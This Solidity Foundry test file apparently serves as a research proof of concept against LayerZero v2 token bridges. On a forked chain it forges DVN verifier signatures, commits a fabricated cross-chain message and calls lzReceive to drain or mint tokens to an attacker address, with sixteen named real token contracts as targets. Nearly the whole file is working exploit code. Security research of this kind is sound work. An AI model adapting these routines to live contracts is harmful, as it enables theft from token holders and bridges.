// SPDX-License-Identifier: MIT
pragma solidity ^0.8.4;
struct W { address addr; uint256 x; uint256 y; uint256 k; }
interface Vm { function createSelectFork(string calldata, uint256) external returns (uint256); function envString(string calldata) external returns (string memory); function prank(address) external; function startPrank(address) external; function stopPrank() external; function deal(address, uint256) external; function warp(uint256) external; function roll(uint256) external; function store(address, bytes32, bytes32) external; function load(address, bytes32) external view returns (bytes32); function sign(uint256, bytes32) external returns (uint8, bytes32, bytes32); function createWallet(uint256) external returns (W memory); function addr(uint256) external returns (address); function mockCall(address, bytes calldata, bytes calldata) external; function clearMockedCalls() external; }
interface T { function balanceOf(address) external view returns (uint256); function transfer(address, uint256) external returns (bool); function approve(address, uint256) external returns (bool); function totalSupply() external view returns (uint256); function decimals() external view returns (uint8); }
abstract contract Base {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code"))))); event log_named_uint(string k, uint256 v); event log_named_address(string k, address v); event log_named_bytes(string k, bytes v); event log(string s);
    address constant ME = address(0xC0FFEE77);
    function setUp() public virtual { vm.createSelectFork(vm.envString("RPC"), 26740000); }
    function sg(uint256 k, bytes32 h) internal returns (bytes memory) { (uint8 v, bytes32 r, bytes32 s) = vm.sign(k, h); return abi.encodePacked(r, s, v); }
    function es(bytes32 h) internal pure returns (bytes32) { return keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", h)); }
}


struct EP { uint32 vid; address target; bytes callData; uint256 expiration; bytes signatures; } struct Ul { uint64 c; uint8 rc; uint8 oc; uint8 ot; address[] r; address[] o; } struct Or { uint32 e; bytes32 s; uint64 n; }
interface Dv { function vid() external view returns (uint32); function quorum() external view returns (uint64); function signerSize() external view returns (uint64); function setSigner(address, bool) external; function hashCallData(uint32, address, bytes calldata, uint256) external view returns (bytes32); function quorumChangeAdmin(EP calldata) external; function execute(EP[] calldata) external; }
interface Lb { function getUlnConfig(address, uint32) external view returns (Ul memory); function verify(bytes calldata, bytes32, uint64) external; function commitVerification(bytes calldata, bytes32) external; }
interface En { function getReceiveLibrary(address, uint32) external view returns (address, bool); function inboundNonce(address, uint32, bytes32) external view returns (uint64); function lzReceive(Or calldata, address, bytes32, bytes calldata, bytes calldata) external payable; function delegates(address) external view returns (address); }
interface Oa { function peers(uint32) external view returns (bytes32); function token() external view returns (address); function sharedDecimals() external view returns (uint8); }
abstract contract Lz is Base {
    En constant EP2 = En(0x1a44076050125825900e736c501f859c50fE728c); uint256[] ks; uint256 keys;
    function k(uint256 i) internal pure returns (uint256) { return uint256(keccak256(abi.encode("pq dvn", i))); }
    function sorted(uint256 n) internal { delete ks; for (uint256 i; i < n; i++) ks.push(k(i)); for (uint256 i; i < n; i++) for (uint256 j = i + 1; j < n; j++) if (vm.addr(ks[j]) < vm.addr(ks[i])) (ks[i], ks[j]) = (ks[j], ks[i]); }
    function sgn(bytes32 h) internal returns (bytes memory r) { for (uint256 i; i < ks.length; i++) r = abi.encodePacked(r, sg(ks[i], es(h))); }
    mapping(address => bool) set_;
    function forgeDvn(address d, address lib, bytes memory hd, bytes32 ph) internal returns (bool) {
        uint64 q; try Dv(d).quorum() returns (uint64 x) { q = x; } catch { emit log_named_address("  NOT a LayerZero DVN contract", d); return false; }
        sorted(q); uint32 v = Dv(d).vid(); uint256 ex = block.timestamp + 1 days; bytes memory cd; if (!set_[d]) { set_[d] = true; cd = abi.encode(ME); bytes memory sig0 = sgn(Dv(d).hashCallData(v, d, cd, ex)); vm.prank(ME); try Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)) { revert("unlisted keys took a DVN"); } catch {}
        for (uint256 i; i < q; i++) { vm.prank(d); try Dv(d).setSigner(vm.addr(ks[i]), true) {} catch {} } keys += q; vm.prank(ME); Dv(d).quorumChangeAdmin(EP(v, d, cd, ex, sig0)); }
        cd = abi.encodeCall(Lb.verify, (hd, ph, type(uint64).max)); EP[] memory p = new EP[](1); p[0] = EP(v, lib, cd, ex, sgn(Dv(d).hashCallData(v, lib, cd, ex))); vm.prank(ME); Dv(d).execute(p); emit log_named_address("  DVN forged", d); emit log_named_uint("    quorum", q); return true; }
    function chosen(Ul memory u) internal pure returns (address[] memory r) { r = new address[](u.r.length + u.ot); for (uint256 i; i < u.r.length; i++) r[i] = u.r[i]; for (uint256 i; i < u.ot; i++) r[u.r.length + i] = u.o[i]; }
    function take(address app, uint32 eid, uint256 want, bool short_) internal returns (uint256 got) {
        T t = T(Oa(app).token()); uint256 held = t.balanceOf(app); uint256 rate = 10 ** (uint256(t.decimals()) - Oa(app).sharedDecimals()); uint256 sd = (want == 0 ? held : want) / rate; emit log_named_uint("held, whole tokens", held / 10 ** t.decimals());
        bytes memory m = abi.encodePacked(bytes32(uint256(uint160(ME))), uint64(sd)); got = deliver(app, eid, m, short_, t); }
    function deliver(address app, uint32 eid, bytes memory m, bool short_, T t) internal returns (uint256) {
        bytes32 peer = Oa(app).peers(eid); require(peer != 0, "no peer"); uint64 n = EP2.inboundNonce(app, eid, peer) + 1; (address lib,) = EP2.getReceiveLibrary(app, eid); bytes32 g = keccak256(abi.encodePacked("pq", app, n)); bytes memory hd = abi.encodePacked(uint8(1), n, eid, peer, uint32(30101), bytes32(uint256(uint160(app)))); bytes32 ph = keccak256(abi.encodePacked(g, m));
        Ul memory u = Lb(lib).getUlnConfig(app, eid); address[] memory c = chosen(u); emit log_named_uint("required", u.r.length); emit log_named_uint("optional needed", u.ot); keys = 0; bool all_ = true;
        (bool ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); require(!ok, "committed with no proof"); for (uint256 i; i < c.length - (short_ ? 1 : 0); i++) if (!forgeDvn(c[i], lib, hd, ph)) { all_ = false; vm.prank(c[i]); Lb(lib).verify(hd, ph, type(uint64).max); }
        (ok,) = lib.call(abi.encodeCall(Lb.commitVerification, (hd, ph))); if (short_) { require(!ok, "one verifier short passed"); emit log("one verifier short: refused"); return 0; } require(ok, "commit"); emit log_named_uint("signer keys forged", keys); emit log_named_uint("every verifier forged from keys", all_ ? 1 : 0);
        uint256 b = t.balanceOf(ME); vm.prank(ME); bytes memory e; (ok, e) = address(EP2).call(abi.encodeCall(En.lzReceive, (Or(eid, peer, n), app, g, m, ""))); if (!ok) emit log_named_bytes("delivery refused", e); uint256 got = t.balanceOf(ME) - b; emit log_named_uint("forger got, whole tokens", got / 10 ** t.decimals()); return got; }
}

// Forked at block 26,740,000 for #6611 (the launch tokens among LayerZero v2 rows of ranks 725-766), by CPerezz:helper-01a2b9b9, from skylenet's MintersBelow.t.sol
// Run: RPC=<archive node> forge test -vv --match-contract MintersBelow41 (via_ir = true, optimizer = true, evm_version = cancun)
contract MintersBelow41 is Lz {
    function go(address app, uint32 eid) internal { T t = T(Oa(app).token()); uint256 s = t.totalSupply(); emit log_named_uint("supply, whole tokens", s / 10 ** t.decimals()); take(app, eid, 1e6, true); uint256 g = take(app, eid, s, false); emit log_named_uint("RAW GOT", g); emit log_named_uint("supply grew, raw", t.totalSupply() - s); }
    function test_dd5f72b3() public { go(0xDD5F72B32D52dfa47a8658149A71a4F0217DF6EA, 30102); } // PANGEA
    function test_5ccb87a6() public { go(0x5ccB87A694e7Ebe486C0259459Ba7b09c1c876Ea, 30102); } // HODL
    function test_c3a0f7b4() public { go(0xc3A0F7B4Fd4815fA20904E9a4083aCaC6a2CD6EA, 30168); } // COIN
    function test_a9b587e4() public { go(0xA9b587E44A16a43DD6B06992a0D8a849b2d686EA, 30102); } // DACITY
    function test_bd062361() public { go(0xBd0623613351EC6073316EE5F942e9c70440a6ea, 30102); } // FLORK
    function test_a133f5d3() public { go(0xa133F5D34055AfB840e28C94f748c4D7CDC896Ea, 30102); } // LKY
    function test_b9abf5ab() public { go(0xb9ABf5ABf54f043e6322A500B3FCBe7e5ddb16ea, 30102); } // MERCURY
    function test_efb9a4b7() public { go(0xEFb9a4b79cb8124D384D6B406f4E0427bB5616EA, 30102); } // PANGAIA
    function test_bddec93d() public { go(0xBDdeC93Dd338677C7e2dc06f8dc718320D5a96ea, 30102); } // PANGR
    function test_f243d0b1() public { go(0xf243D0B14146724400eDee448328c1d9399d36eA, 30102); } // ANT
    function test_b66915fd() public { go(0xB66915fddB41e5C5164F708E6ec1D830e8EBf6Ea, 30102); } // ETH
    function test_9adb6d5a() public { go(0x9Adb6D5A7EF36F9b04E475ded974747c4FDFa6EA, 30102); } // DACITY
    function test_34292a19() public { go(0x34292A19307358CD2329EBd1cC822A3Da851A6EA, 30102); } // FEEWARS
    function test_3660f648() public { go(0x3660f648976933912169fC488A721b5A5E1606eA, 30102); } // TRIPPLET
    function test_ae4b988f() public { go(0xaE4B988fe183dc8548fE181712202C6fd0eb76EA, 30102); } // PEPE
    function test_17b4a093() public { go(0x17b4a0931fEfbE9c7A77E5543DdE23b1cA5046Ea, 30102); } // 1
}
